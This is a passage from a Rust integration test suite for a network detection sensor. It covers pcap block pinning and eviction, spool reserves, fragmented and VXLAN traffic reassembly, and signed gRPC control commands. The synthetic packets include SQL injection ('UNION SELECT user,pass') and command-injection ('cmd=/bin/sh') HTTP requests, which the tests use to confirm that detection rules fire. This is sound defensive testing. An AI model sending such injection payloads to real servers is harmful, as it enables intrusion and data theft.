    let cid0 = community_id_v1(
        0,
        IP_PROTO_TCP,
        IpAddr::V4(Ipv4Addr::new(10, 1, 0, 1)),
        IpAddr::V4(Ipv4Addr::new(10, 1, 0, 2)),
        1111,
        80,
    );
    ring.record_packet(
        &cid0,
        1_700_000_000_000_000_000,
        LinkType::Ethernet,
        &sample_pkt,
    )
    .unwrap();
    let first_block_id = ring.block_ids()[0];
    let first_block_path = ring.root().join(format!("block-{first_block_id:020}.pcap"));
    assert!(first_block_path.is_file());

    // Hold pin guard while flooding enough normal traffic to trigger eviction of first_block_id.
    let pin = ring.pin_block(first_block_id).expect("pin first block");
    for i in 1..60u16 {
        let cid = community_id_v1(
            0,
            IP_PROTO_TCP,
            IpAddr::V4(Ipv4Addr::new(10, 2, 0, (i % 250) as u8)),
            IpAddr::V4(Ipv4Addr::new(10, 2, 1, 1)),
            2000 + i,
            80,
        );
        ring.record_packet(
            &cid,
            1_700_000_001_000_000_000 + u64::from(i),
            LinkType::Ethernet,
            &sample_pkt,
        )
        .unwrap();
    }
    assert!(
        first_block_path.is_file(),
        "pinned block must remain on disk until in-flight FETCH_ARTIFACT drops guard"
    );
    drop(pin);
    // If block was evicted with deferred_unlink while pinned, it is now unlinked (or still retained if un-evicted).
    if !ring.block_ids().contains(&first_block_id) {
        assert!(
            !first_block_path.exists(),
            "deferred-unlink block must be removed immediately when last pin drops"
        );
    }

    // 2. open_safe_file_under rejects symlinks inside forensic root (O_NOFOLLOW).
    #[cfg(unix)]
    {
        use std::os::unix::fs::symlink;
        let vault_root = dir.0.join("sym-vault");
        fs::create_dir_all(&vault_root).unwrap();
        let outside = dir.0.join("secret-outside.txt");
        fs::write(&outside, b"top-secret").unwrap();
        let fake_sha = "a".repeat(64);
        symlink(&outside, vault_root.join(&fake_sha)).unwrap();
        assert!(
            xdr_ndr_sensor::forensics::open_safe_file_under(&vault_root, &fake_sha).is_err(),
            "open_safe_file_under must refuse symlink via O_NOFOLLOW"
        );
    }

    // 3. L1-HIGH-03: Mixed batch above 85% watermark strips Low events so Critical enters 15% reserve.
    let health = SensorHealth::new();
    let spool_limit: u64 = 4 * 1024 * 1024 + 512 * 1024; // ~4.5 MiB (85% ~ 3.825 MiB)
    let queue =
        SpoolQueue::open(&dir.0.join("spool-split"), spool_limit, Arc::clone(&health)).unwrap();
    // Fill past 85% with incompressible random-looking Low events (~1.2 MiB each x 3 -> ~3.6 MiB + overhead).
    let mut state = 0x1234_5678_9abc_def1u64;
    let mut make_incompressible = |len: usize| -> String {
        let mut s = String::with_capacity(len);
        for _ in 0..len {
            state ^= state << 13;
            state ^= state >> 7;
            state ^= state << 17;
            s.push(char::from(b'a' + (state % 26) as u8));
        }
        s
    };
    let (_spool_stop_tx, mut spool_stop_rx) = tokio::sync::watch::channel(false);
    for _ in 0..6 {
        let filler = xdr_proto::pb::AgentEvent {
            agent_id: "a".into(),
            class_uid: 4001,
            priority: EventPriority::Low as i32,
            raw_json: make_incompressible(800_000),
            ..Default::default()
        };
        let mut b = vec![filler];
        persist_batch(&queue, &mut b, &mut spool_stop_rx)
            .await
            .unwrap();
    }
    // Now queue is at/near 85% watermark: submit mixed batch (1 Low + 1 Critical).
    let low_ev = xdr_proto::pb::AgentEvent {
        agent_id: "a".into(),
        class_uid: 4001,
        priority: EventPriority::Low as i32,
        raw_json: make_incompressible(700_000),
        ..Default::default()
    };
    let crit_ev = xdr_proto::pb::AgentEvent {
        agent_id: "a".into(),
        class_uid: 2004,
        priority: EventPriority::Critical as i32,
        raw_json: r#"{"class_uid":2004,"rule":"critical-reserve-proof"}"#.into(),
        ..Default::default()
    };
    let mut mixed = vec![low_ev, crit_ev];
    persist_batch(&queue, &mut mixed, &mut spool_stop_rx)
        .await
        .unwrap();
    assert!(mixed.is_empty());
    // Drain all batches and confirm the Critical alert survived into the 15% reserve!
    let mut found_critical = false;
    while let Some(batch) = queue.with_spool(|s| s.front()).unwrap() {
        if batch
            .events
            .iter()
            .any(|e| e.raw_json.contains("critical-reserve-proof"))
        {
            found_critical = true;
        }
        let seq = batch.sequence;
        let len = batch.events.len() as u64;
        queue.with_spool(|s| s.acknowledge(seq, len)).unwrap();
    }
    assert!(
        found_critical,
        "Critical alert must survive into 15% Spool reserve when mixed batch crosses 85% watermark"
    );

    // 4. Real CLI binary `xdr-ndr-sensor replay --pcap ... --out ... --seed 42` E2E test.
    let cli_pcap = dir.0.join("cli.pcap");
    let cli_out = dir.0.join("cli-out.jsonl");
    let cli_ip = [10, 5, 5, 1];
    let srv_ip = [10, 5, 5, 2];
    let sqli = b"GET /items?id=1+UNION+SELECT+1,2 HTTP/1.1\r\nHost: shop.local\r\n\r\n";
    let p1 = mk_eth_ipv4(
        cli_ip,
        srv_ip,
        IP_PROTO_TCP,
        1,
        &mk_tcp(cli_ip, srv_ip, 40000, 80, 10, 0, 0x02, b""),
    );
    let p2 = mk_eth_ipv4(
        srv_ip,
        cli_ip,
        IP_PROTO_TCP,
        2,
        &mk_tcp(srv_ip, cli_ip, 80, 40000, 20, 11, 0x12, b""),
    );
    let p3 = mk_eth_ipv4(
        cli_ip,
        srv_ip,
        IP_PROTO_TCP,
        3,
        &mk_tcp(cli_ip, srv_ip, 40000, 80, 11, 21, 0x18, sqli),
    );
    let pcap_data = encode_classic_pcap(
        LinkType::Ethernet,
        true,
        &[
            (1_700_000_000_000_000_000, &p1),
            (1_700_000_000_001_000_000, &p2),
            (1_700_000_000_002_000_000, &p3),
        ],
    )
    .unwrap();
    fs::write(&cli_pcap, pcap_data).unwrap();

    let status = std::process::Command::new(env!("CARGO_BIN_EXE_xdr-ndr-sensor"))
        .args([
            "replay",
            "--pcap",
            cli_pcap.to_str().unwrap(),
            "--out",
            cli_out.to_str().unwrap(),
            "--seed",
            "42",
        ])
        .status()
        .expect("spawn xdr-ndr-sensor binary");
    assert!(status.success(), "CLI replay failed: {status}");
    let out_text = fs::read_to_string(&cli_out).unwrap();
    let expected_cid = community_id_v1(
        42,
        IP_PROTO_TCP,
        IpAddr::V4(Ipv4Addr::from(cli_ip)),
        IpAddr::V4(Ipv4Addr::from(srv_ip)),
        40000,
        80,
    );
    assert!(out_text.contains("builtin.http.sqli_union"));
    assert!(out_text.contains(&expected_cid));
}

// ---------------------------------------------------------------------------
// Gate R2 Regression Helpers
// ---------------------------------------------------------------------------

fn mk_eth_ipv4_frag(
    src: [u8; 4],
    dst: [u8; 4],
    proto: u8,
    id: u16,
    frag_offset_bytes: u16,
    more_fragments: bool,
    payload: &[u8],
) -> Vec<u8> {
    assert_eq!(
        frag_offset_bytes % 8,
        0,
        "IPv4 frag offset must be multiple of 8"
    );
    let total_len = (20 + payload.len()) as u16;
    let flags_frag: u16 =
        ((if more_fragments { 1u16 } else { 0u16 }) << 13) | (frag_offset_bytes / 8);
    let mut ip = vec![0u8; 20];
    ip[0] = 0x45;
    ip[2..4].copy_from_slice(&total_len.to_be_bytes());
    ip[4..6].copy_from_slice(&id.to_be_bytes());
    ip[6..8].copy_from_slice(&flags_frag.to_be_bytes());
    ip[8] = 64;
    ip[9] = proto;
    ip[12..16].copy_from_slice(&src);
    ip[16..20].copy_from_slice(&dst);
    let csum = compute_ipv4_checksum(&ip);
    ip[10..12].copy_from_slice(&csum.to_be_bytes());

    let mut frame = Vec::with_capacity(14 + ip.len() + payload.len());
    frame.extend_from_slice(&[0x00, 0x11, 0x22, 0x33, 0x44, 0x55]);
    frame.extend_from_slice(&[0x66, 0x77, 0x88, 0x99, 0xaa, 0xbb]);
    frame.extend_from_slice(&0x0800u16.to_be_bytes());
    frame.extend_from_slice(&ip);
    frame.extend_from_slice(payload);
    frame
}

fn wrap_vxlan(
    outer_src: [u8; 4],
    outer_dst: [u8; 4],
    outer_sport: u16,
    outer_id: u16,
    vni: u32,
    inner_eth: &[u8],
) -> Vec<u8> {
    let mut vxlan = vec![
        0x08,
        0,
        0,
        0,
        ((vni >> 16) & 0xff) as u8,
        ((vni >> 8) & 0xff) as u8,
        (vni & 0xff) as u8,
        0,
    ];
    vxlan.extend_from_slice(inner_eth);
    mk_eth_ipv4(
        outer_src,
        outer_dst,
        IP_PROTO_UDP,
        outer_id,
        &mk_udp(outer_src, outer_dst, outer_sport, 4789, &vxlan),
    )
}

struct VecPacketSource {
    items: std::collections::VecDeque<PacketPoll>,
    stats_queue: std::collections::VecDeque<CaptureStats>,
}

impl VecPacketSource {
    fn from_packets(pkts: Vec<(u64, Vec<u8>)>) -> Self {
        let items = pkts
            .into_iter()
            .map(|(ts_ns, data)| {
                PacketPoll::Packet(CapturedPacket {
                    ts_ns,
                    link_type: LinkType::Ethernet,
                    meta: PacketMeta::default(),
                    data,
                })
            })
            .collect();
        Self {
            items,
            stats_queue: std::collections::VecDeque::new(),
        }
    }
}

impl PacketSource for VecPacketSource {
    fn backend_name(&self) -> &'static str {
        "mock-vec-source"
    }

    fn next_packet(&mut self) -> io::Result<PacketPoll> {
        Ok(self.items.pop_front().unwrap_or(PacketPoll::Eof))
    }

    fn poll_stats_delta(&mut self) -> CaptureStats {
        self.stats_queue.pop_front().unwrap_or_default()
    }
}

async fn spawn_delayed_mock_put_server(
    delay: Duration,
    status_line: &'static str,
) -> (String, tokio::sync::oneshot::Receiver<(String, Vec<u8>)>) {
    let listener = TcpListener::bind("127.0.0.1:0").await.expect("bind");
    let addr = listener.local_addr().expect("addr");
    let (tx, rx) = tokio::sync::oneshot::channel();
    tokio::spawn(async move {
        let (mut sock, _) = listener.accept().await.expect("accept");
        let mut raw = Vec::new();
        let mut buf = [0u8; 4096];
        let header_end = loop {
            let n = sock.read(&mut buf).await.expect("read");
            if n == 0 {
                break None;
            }
            raw.extend_from_slice(&buf[..n]);
            if let Some(pos) = raw.windows(4).position(|w| w == b"\r\n\r\n") {
                break Some(pos + 4);
            }
        }
        .expect("complete HTTP header");

        let head = String::from_utf8_lossy(&raw[..header_end]).into_owned();
        let content_len: usize = head
            .lines()
            .find_map(|l| {
                let (k, v) = l.split_once(':')?;
                k.trim()
                    .eq_ignore_ascii_case("content-length")
                    .then(|| v.trim().parse().ok())
                    .flatten()
            })
            .unwrap_or(0);
        while raw.len() < header_end + content_len {
            let n = sock.read(&mut buf).await.expect("read body");
            if n == 0 {
                break;
            }
            raw.extend_from_slice(&buf[..n]);
        }
        let body = raw[header_end..header_end + content_len].to_vec();
        tokio::time::sleep(delay).await;
        let resp =
            format!("HTTP/1.1 {status_line}\r\nContent-Length: 0\r\nConnection: close\r\n\r\n");
        let _ = sock.write_all(resp.as_bytes()).await;
        let _ = tx.send((head, body));
    });
    (format!("http://{addr}/slow/upload?sig=test"), rx)
}

// ---------------------------------------------------------------------------
// Test 7 (R-L4-C04): Multi-Worker (workers = 4) Fragmented TCP Attack &
//        Asymmetric-Outer-Port VXLAN Bidirectional Attack + Summed Health Stats
// ---------------------------------------------------------------------------

#[test]
fn r_l4_c04_multi_worker_fragmented_tcp_and_vxlan_sharding_with_summed_stats() {
    let dir = TempDir::new("c04-multiworker");
    let health = SensorHealth::new();
    let policy_mgr = PolicyManager::new(dir.0.join("network-policy.dsse.json"), 0).unwrap();
    let shared_agent_id = Arc::new(ArcSwap::from_pointee("multi-worker-agent".to_string()));

    let mut pkts: Vec<(u64, Vec<u8>)> = Vec::new();
    let mut ts = 1_700_000_000_000_000_000u64;

    // 1. Fragmented TCP SQLi attack (unfragmented SYN + SYN-ACK + 2 IPv4 fragments).
    let cli_f = [10, 40, 1, 10];
    let srv_f = [10, 40, 2, 20];
    let sqli_http = b"GET /search?q=1+UNION+SELECT+user,pass HTTP/1.1\r\nHost: frag.local\r\n\r\n";
    let tcp_sqli = mk_tcp(cli_f, srv_f, 44100, 80, 101, 501, 0x18, sqli_http);
    let frag0 = mk_eth_ipv4_frag(cli_f, srv_f, IP_PROTO_TCP, 777, 0, true, &tcp_sqli[..24]);
    let frag1 = mk_eth_ipv4_frag(cli_f, srv_f, IP_PROTO_TCP, 777, 24, false, &tcp_sqli[24..]);

    pkts.push((
        ts,
        mk_eth_ipv4(
            cli_f,
            srv_f,
            IP_PROTO_TCP,
            775,
            &mk_tcp(cli_f, srv_f, 44100, 80, 100, 0, 0x02, b""),
        ),
    ));
    ts += 1_000_000;
    pkts.push((
        ts,
        mk_eth_ipv4(
            srv_f,
            cli_f,
            IP_PROTO_TCP,
            776,
            &mk_tcp(srv_f, cli_f, 80, 44100, 500, 101, 0x12, b""),
        ),
    ));
    ts += 1_000_000;
    pkts.push((ts, frag0));
    ts += 1_000_000;
    pkts.push((ts, frag1));
    ts += 5_000_000;

    // 2. Asymmetric-outer-port VXLAN bidirectional HTTP RCE attack (random outer UDP ports per packet!).
    let cli_v = [10, 50, 1, 11];
    let srv_v = [10, 50, 2, 22];
    let rce_req = b"GET /run?cmd=/bin/sh HTTP/1.1\r\nHost: vxlan.local\r\n\r\n";
    let rce_resp = b"HTTP/1.1 200 OK\r\nContent-Length: 2\r\n\r\nok";
    let inner_syn = mk_eth_ipv4(
        cli_v,
        srv_v,
        IP_PROTO_TCP,
        1,
        &mk_tcp(cli_v, srv_v, 51000, 8080, 1000, 0, 0x02, b""),
    );
    let inner_synack = mk_eth_ipv4(
        srv_v,
        cli_v,
        IP_PROTO_TCP,
        2,
        &mk_tcp(srv_v, cli_v, 8080, 51000, 2000, 1001, 0x12, b""),
    );
    let inner_req = mk_eth_ipv4(
        cli_v,
        srv_v,
        IP_PROTO_TCP,
        3,
        &mk_tcp(cli_v, srv_v, 51000, 8080, 1001, 2001, 0x18, rce_req),
    );
    let inner_resp = mk_eth_ipv4(
        srv_v,
        cli_v,
        IP_PROTO_TCP,
        4,
        &mk_tcp(
            srv_v,
            cli_v,
            8080,
            51000,
            2001,
            1001 + rce_req.len() as u32,
            0x18,
            rce_resp,
        ),
    );
    // Deliberately vary outer UDP source ports across EVERY packet & direction!
    pkts.push((
        ts,
        wrap_vxlan(
            [172, 16, 0, 1],
            [172, 16, 0, 2],
            61111,
            10,
            4242,
            &inner_syn,
        ),
    ));
    ts += 1_000_000;
    pkts.push((
        ts,
        wrap_vxlan(
            [172, 16, 0, 2],
            [172, 16, 0, 1],
            52222,
            11,
            4242,
            &inner_synack,
        ),
    ));
    ts += 1_000_000;
    pkts.push((
        ts,
        wrap_vxlan(
            [172, 16, 0, 1],
            [172, 16, 0, 2],
            63333,
            12,
            4242,
            &inner_req,
        ),
    ));
    ts += 1_000_000;
    pkts.push((
        ts,
        wrap_vxlan(
            [172, 16, 0, 2],
            [172, 16, 0, 1],
            54444,
            13,
            4242,
            &inner_resp,
        ),
    ));
    ts += 5_000_000;

    // 3. Additional distinct IP-pair benign flows to ensure traffic spans multiple worker shards.
    let mut used_shards = std::collections::HashSet::new();
    for i in 0u8..16 {
        let a = [10, 60, i, 1];
        let b = [10, 61, i, 2];
        let pkt = mk_eth_ipv4(
            a,
            b,
            IP_PROTO_UDP,
            100 + u16::from(i),
            &mk_udp(
                a,
                b,
                50000 + u16::from(i),
                53,
                &build_dns_query(u16::from(i), "ok.example.com"),
            ),
        );
        used_shards.insert(symmetric_inner_flow_shard(
            LinkType::Ethernet,
            &pkt,
            PacketMeta::default(),
            4,
        ));
        pkts.push((ts, pkt));
        ts += 1_000_000;
    }
    assert!(
        used_shards.len() >= 3,
        "test traffic must exercise multiple shards out of 4 (used={used_shards:?})"
    );

    let expected_packets = pkts.len() as u64;
    let expected_bytes: u64 = pkts.iter().map(|(_, d)| d.len() as u64).sum();

    let mut source = VecPacketSource::from_packets(pkts);
    let emitted = Arc::new(Mutex::new(Vec::new()));
    let emit_ref = Arc::clone(&emitted);

    let stats = process_packet_source_multi_worker(
        &mut source,
        4,
        shared_agent_id,
        policy_mgr,
        None,
        Arc::clone(&health),
        true,
        Arc::new(move |ev| emit_ref.lock().unwrap().push(ev)),
    )
    .expect("multi-worker pipeline succeeds");

    let events = emitted.lock().unwrap();
    let has_rule = |rid: &str| {
        events.iter().any(|e| {
            e.class_uid == 2004 && e.attributes.get("rule_id").map(String::as_str) == Some(rid)
        })
    };
    assert!(
        has_rule("builtin.http.sqli_union"),
        "fragmented TCP SQLi attack must reassemble and fire on 4 workers"
    );
    assert!(
        has_rule("builtin.http.rce_command_injection"),
        "asymmetric-outer-port VXLAN RCE attack must correlate and fire on 4 workers"
    );
    assert_eq!(stats.packets_processed, expected_packets);
    assert_eq!(stats.bytes_processed, expected_bytes);
    assert!(stats.ip_fragments_reassembled >= 1);

    // Health snapshot MUST report exact SUMMED stats across all 4 workers (no .store() clobbering!).
    let snap = health.snapshot();
    assert_eq!(snap.engine_packets_processed, expected_packets);
    assert_eq!(snap.engine_bytes_processed, expected_bytes);
    assert_eq!(snap.engine_findings_emitted, stats.findings_emitted);
    assert!(snap.engine_findings_emitted >= 2);
}

// ---------------------------------------------------------------------------
// Test 8 (R-L4-C10): Concurrent Pin-Drop + Eviction Stress (Zero Orphaned PCAPs)
//        & Alert-Pinned Index Survival Under Benign Flow Flooding
// ---------------------------------------------------------------------------

#[test]
fn r_l4_c10_concurrent_pin_eviction_zero_orphans_and_alert_index_survival() {
    // (a) Concurrent pin-drop + eviction stress test: zero orphaned `.pcap` files left on disk.
    let dir_stress = TempDir::new("c10-stress");
    let ring =
        PcapRing::with_block_size(&dir_stress.0.join("ring"), 16 * 1024, 64 * 1024, 1024).unwrap();
    let done = Arc::new(AtomicBool::new(false));

    let mut readers = Vec::new();
    for _ in 0..4 {
        let r = Arc::clone(&ring);
        let d = Arc::clone(&done);
        readers.push(std::thread::spawn(move || {
            while !d.load(Ordering::Relaxed) {
                for bid in r.block_ids() {
                    let guard = r.pin_block(bid);
                    std::thread::yield_now();
                    drop(guard);
                }
            }
        }));
    }

    let payload = vec![0x5au8; 450];
    for i in 0u32..400 {
        let cid = community_id_v1(
            0,
            IP_PROTO_TCP,
            IpAddr::V4(Ipv4Addr::new(
                10,
                ((i >> 8) & 0xff) as u8,
                (i & 0xff) as u8,
                1,
            )),
            IpAddr::V4(Ipv4Addr::new(10, 99, 0, 1)),
            (10_000 + (i % 50_000)) as u16,
            80,
        );
        ring.record_packet(
            &cid,
            1_700_000_000_000_000_000 + u64::from(i) * 1000,
            LinkType::Ethernet,
            &payload,
        )
        .unwrap();
    }
    done.store(true, Ordering::Release);
    for h in readers {
        h.join().unwrap();
    }

    let live_ids: std::collections::HashSet<u64> = ring.block_ids().into_iter().collect();
    let mut disk_files = Vec::new();
    for ent in fs::read_dir(ring.root()).unwrap() {
        let name = ent.unwrap().file_name().to_string_lossy().into_owned();
        if name.starts_with("block-") && name.ends_with(".pcap") {
            disk_files.push(name);
        }
    }
    assert_eq!(
        disk_files.len(),
        live_ids.len(),
        "zero orphaned .pcap blocks may remain after concurrent pin/eviction (disk={disk_files:?}, live={live_ids:?})"
    );
    for bid in &live_ids {
        assert!(
            ring.root().join(format!("block-{bid:020}.pcap")).is_file(),
            "every live block_id must exist on disk"
        );
    }

    // (b) Alert-pinned index eviction survival under benign flow flood past index cap.
    let dir_idx = TempDir::new("c10-index");
    let index_cap = 64usize;
    let ring_idx = PcapRing::with_limits(
        &dir_idx.0.join("ring"),
        512 * 1024,
        64 * 1024,
        16 * 1024,
        index_cap,
    )
    .unwrap();

    let alert_cid = community_id_v1(
        0,
        IP_PROTO_TCP,
        IpAddr::V4(Ipv4Addr::new(10, 77, 0, 1)),
        IpAddr::V4(Ipv4Addr::new(10, 77, 0, 2)),
        44444,
        443,
    );
    let atk_pkt_1 = mk_eth_ipv4(
        [10, 77, 0, 1],
        [10, 77, 0, 2],
        IP_PROTO_TCP,
        1,
        &mk_tcp(
            [10, 77, 0, 1],
            [10, 77, 0, 2],
            44444,
            443,
            1,
            0,
            0x18,
            b"ATTACK-1",
        ),
    );
    let atk_pkt_2 = mk_eth_ipv4(
        [10, 77, 0, 2],
        [10, 77, 0, 1],
        IP_PROTO_TCP,
        2,
        &mk_tcp(
            [10, 77, 0, 2],
            [10, 77, 0, 1],
            443,
            44444,
            1,
            9,
            0x18,
            b"ATTACK-2",
        ),
    );
    ring_idx
        .record_packet(
            &alert_cid,
            1_700_000_000_000_000_000,
            LinkType::Ethernet,
            &atk_pkt_1,
        )
        .unwrap();
    ring_idx
        .record_packet(
            &alert_cid,
            1_700_000_000_001_000_000,
            LinkType::Ethernet,
            &atk_pkt_2,
        )
        .unwrap();
    ring_idx.mark_alert_flow(&alert_cid);

    // Flood `index_cap + 500` distinct benign flows!
    let benign_pkt = mk_eth_ipv4(
        [192, 168, 1, 1],
        [192, 168, 2, 2],
        IP_PROTO_UDP,
        1,
        &mk_udp(
            [192, 168, 1, 1],
            [192, 168, 2, 2],
            5000,
            53,
            b"benign-flood",
        ),
    );
    for i in 0..(index_cap + 500) {
        let benign_cid = community_id_v1(
            0,
            IP_PROTO_UDP,
            IpAddr::V4(Ipv4Addr::new(
                192,
                168,
                ((i >> 8) & 0xff) as u8,
                (i & 0xff) as u8,
            )),
            IpAddr::V4(Ipv4Addr::new(192, 168, 99, 99)),
            10_000 + (i as u16),
            53,
        );
        ring_idx
            .record_packet(
                &benign_cid,
                1_700_000_010_000_000_000 + (i as u64) * 1000,
                LinkType::Ethernet,
                &benign_pkt,
            )
            .unwrap();
    }

    // Alert flow MUST still be sliceable and recover both original attack packets!
    let staged = ring_idx
        .slice_flow_to_staging(
            &alert_cid,
            None,
            &dir_idx.0.join("staging"),
            1024 * 1024,
            false,
        )
        .expect("alert-pinned flow index must survive benign index flood");
    let mut reader = PcapReader::open_path(&staged.staged_path).unwrap();
    let r1 = reader.read_next().unwrap().expect("attack pkt 1");
    let r2 = reader.read_next().unwrap().expect("attack pkt 2");
    assert!(reader.read_next().unwrap().is_none());
    assert_eq!(r1.data, atk_pkt_1);
    assert_eq!(r2.data, atk_pkt_2);
}

// ---------------------------------------------------------------------------
// Test 9 (R-L4-C12): Non-Blocking FETCH_ARTIFACT + Concurrent APPLY_NETWORK_POLICY
//        (< 500ms) + Dynamic Shared agent_id + gRPC Receipt ACK (Zero Leak)
// ---------------------------------------------------------------------------

struct MockGrpcControlServer {
    assigned_agent_id: String,
    commands_to_send: Mutex<Vec<DsseEnvelope>>,
    reported_receipts: Arc<Mutex<Vec<CommandResult>>>,
    health_reports: Arc<AtomicU64>,
}

#[tonic::async_trait]
impl AgentService for MockGrpcControlServer {
    async fn register(
        &self,
        _request: tonic::Request<RegisterRequest>,
    ) -> Result<tonic::Response<RegisterResponse>, tonic::Status> {
        Ok(tonic::Response::new(RegisterResponse {
            agent_id: self.assigned_agent_id.clone(),
            ..Default::default()
        }))
    }

    async fn report_health(
        &self,
        _request: tonic::Request<HealthRequest>,
    ) -> Result<tonic::Response<HealthAck>, tonic::Status> {
        self.health_reports.fetch_add(1, Ordering::Relaxed);
        Ok(tonic::Response::new(HealthAck::default()))
    }

    type CommandsStream =
        Pin<Box<dyn Stream<Item = Result<DsseEnvelope, tonic::Status>> + Send + 'static>>;

    async fn commands(
        &self,
        request: tonic::Request<tonic::Streaming<CommandResult>>,
    ) -> Result<tonic::Response<Self::CommandsStream>, tonic::Status> {
        let mut inbound = request.into_inner();
        let _handshake = tokio_stream::StreamExt::next(&mut inbound).await;
        let envs = std::mem::take(&mut *self.commands_to_send.lock().unwrap());
        let (tx, rx) = tokio::sync::mpsc::channel(16);
        tokio::spawn(async move {
            for env in envs {
                if tx.send(Ok(env)).await.is_err() {
                    break;
                }
            }
            // Keep stream open until test shuts down.
            while let Some(Ok(_)) = tokio_stream::StreamExt::next(&mut inbound).await {}
        });
        Ok(tonic::Response::new(Box::pin(ReceiverStream::new(rx))))
    }

    async fn report_command_result(
        &self,
        request: tonic::Request<CommandResult>,
    ) -> Result<tonic::Response<CommandResultAck>, tonic::Status> {
        let res = request.into_inner();
        let cmd_id = res.command_id.clone();
        self.reported_receipts.lock().unwrap().push(res);
        Ok(tonic::Response::new(CommandResultAck {
            command_id: cmd_id,
        }))
    }

    type DownloadAgentStream =
        Pin<Box<dyn Stream<Item = Result<AgentChunk, tonic::Status>> + Send + 'static>>;

    async fn download_agent(
        &self,
        _request: tonic::Request<DownloadRequest>,
    ) -> Result<tonic::Response<Self::DownloadAgentStream>, tonic::Status> {
        Err(tonic::Status::unimplemented("not used"))
    }
}

#[tokio::test]
async fn r_l4_c12_non_blocking_fetch_artifact_dynamic_agent_id_and_grpc_receipt_ack() {
    let dir = TempDir::new("c12-grpc");
    let enrolled_id = uuid::Uuid::new_v4().to_string();
    let health = SensorHealth::new();
    let queue =
        SpoolQueue::open(&dir.0.join("spool"), 16 * 1024 * 1024, Arc::clone(&health)).unwrap();

    let cmd_sk = SigningKey::from_bytes(&[41u8; 32]);
    let pol_sk = SigningKey::from_bytes(&[42u8; 32]);
    let trust = TrustState {
        root: None,
        command_signer: Some(RoleKey {
            pubkey: cmd_sk.verifying_key().to_bytes(),
            key_epoch: 1,
            min_valid_key_epoch: 1,
        }),
        policy_signer: Some(RoleKey {
            pubkey: pol_sk.verifying_key().to_bytes(),
            key_epoch: 1,
            min_valid_key_epoch: 1,
        }),
        release_signer: None,
    };

    let policy_mgr = PolicyManager::new(dir.0.join("network-policy.dsse.json"), 0).unwrap();
    let ring = PcapRing::open(&dir.0.join("pcap-ring"), 256 * 1024, 64 * 1024).unwrap();
    let vault = CarvedVault::open(&dir.0.join("carved"), 256 * 1024).unwrap();
    let sample_bytes = b"\x7fELF\x02\x01slow-upload-artifact-bytes";
    let sample_sha = hex_lower(&Sha256::digest(sample_bytes));
    vault.store_bytes(&sample_sha, sample_bytes).unwrap();

    let forensics = ForensicsManager::new(
        ring,
        vault,
        dir.0.join("staging"),
        UploadSecurityPolicy::local_test_loopback(),
    )
    .unwrap();

    // Start slow presigned PUT server sleeping 2 seconds!
    let (slow_put_url, slow_put_rx) =
        spawn_delayed_mock_put_server(Duration::from_secs(2), "200 OK").await;

    let now = now_unix_secs();
    let (fetch_cmd_id, fetch_env) = sign_openc2_envelope(
        &cmd_sk,
        &enrolled_id,
        OpenC2Action::Copy,
        OpenC2Target::XdrArtifact(xdr_proto::OpenC2ArtifactSpec {
            source_kind: xdr_proto::OpenC2ArtifactSourceKind::NetworkExtractedFile,
            path: String::new(),
            pid: 0,
            process_guid: String::new(),
            container_id: String::new(),
            max_bytes: 0,
            compress_gzip: false,
            expected_sha256: String::new(),
            upload_url: slow_put_url,
            upload_headers: Default::default(),
            artifact_id: sample_sha.clone(),
        }),
        1,
        now,
    );
    let v7_policy = NetSecPolicy {
        policy_version: 7,
        ..NetSecPolicy::default()
    };
    let v7_bundle = sign_network_policy_bundle(&pol_sk, "fleet", &v7_policy, 1);
    let (pol_cmd_id, pol_env) = sign_openc2_envelope(
        &cmd_sk,
        &enrolled_id,
        OpenC2Action::Update,
        OpenC2Target::XdrNetworkPolicy {
            policy_json: String::new(),
            policy_version: 7,
            bundle_dsse: Some(DsseDoc::from_pb(&v7_bundle)),
        },
        1,
        now,
    );

    let reported_receipts = Arc::new(Mutex::new(Vec::new()));
    let health_reports = Arc::new(AtomicU64::new(0));
    let mock_srv = MockGrpcControlServer {
        assigned_agent_id: enrolled_id.clone(),
        commands_to_send: Mutex::new(vec![fetch_env, pol_env]),
        reported_receipts: Arc::clone(&reported_receipts),
        health_reports: Arc::clone(&health_reports),
    };

    let listener = TcpListener::bind("127.0.0.1:0").await.unwrap();
    let grpc_addr = listener.local_addr().unwrap();
    let incoming = TcpListenerStream::new(listener);
    let srv_handle = tokio::spawn(async move {
        let _ = tonic::transport::Server::builder()
            .add_service(AgentServiceServer::new(mock_srv))
            .serve_with_incoming(incoming)
            .await;
    });

    // Shared agent_id starts as "unregistered" and MUST dynamically update on Register!
    let shared_agent_id = Arc::new(ArcSwap::from_pointee("unregistered".to_string()));
    let (stop_tx, stop_rx) = tokio::sync::watch::channel(false);
    let started = Instant::now();

    let ctrl_task = tokio::spawn(run_grpc_control_loop(
        ControlLoopContext {
            endpoint: format!("http://{grpc_addr}"),
            agent_id: Arc::clone(&shared_agent_id),
            queue: queue.clone(),
            trust: Arc::new(Mutex::new(trust)),
            policy_mgr: Arc::clone(&policy_mgr),
            forensics: Arc::clone(&forensics),
            health: Arc::clone(&health),
            keepalive_interval_secs: 60,
        },
        stop_rx,
    ));

    // Wait for APPLY_NETWORK_POLICY v7 to complete while 2s FETCH_ARTIFACT is still uploading!
    let pol_done_elapsed = loop {
        if policy_mgr.applied_version() == 7 {
            break started.elapsed();
        }
        assert!(
            started.elapsed() < Duration::from_secs(2),
            "APPLY_NETWORK_POLICY was head-of-line blocked by slow FETCH_ARTIFACT!"
        );
        tokio::time::sleep(Duration::from_millis(10)).await;
    };
    assert!(
        pol_done_elapsed < Duration::from_millis(500),
        "concurrent APPLY_NETWORK_POLICY must complete in < 500ms while 2s upload is in flight (took {pol_done_elapsed:?})"
    );

    // Dynamic agent_id MUST have updated immediately from "unregistered" -> enrolled_id!
    assert_eq!(shared_agent_id.load().as_str(), enrolled_id.as_str());

    // Verify dynamic agent_id propagates immediately to both capture pipeline & DataExporter!
    let sqli_pkt = mk_eth_ipv4(
        [10, 1, 2, 3],
        [10, 1, 2, 4],
        IP_PROTO_TCP,
        1,
        &mk_tcp(
            [10, 1, 2, 3],
            [10, 1, 2, 4],
            40001,
            80,
            10,
            0,
            0x18,
            b"GET /x HTTP/1.1\r\nHost: a\r\n\r\n",
        ),
    );
    let mut one_pkt_src =
        VecPacketSource::from_packets(vec![(1_700_000_000_000_000_000, sqli_pkt)]);
    let mut cap_events = Vec::new();
    process_packet_source(
        &mut one_pkt_src,
        &shared_agent_id,
        &policy_mgr,
        None,
        &health,
        true,
        |ev| cap_events.push(ev),
    )
    .unwrap();
    assert!(!cap_events.is_empty());
    assert!(
        cap_events.iter().all(|e| e.agent_id == enrolled_id),
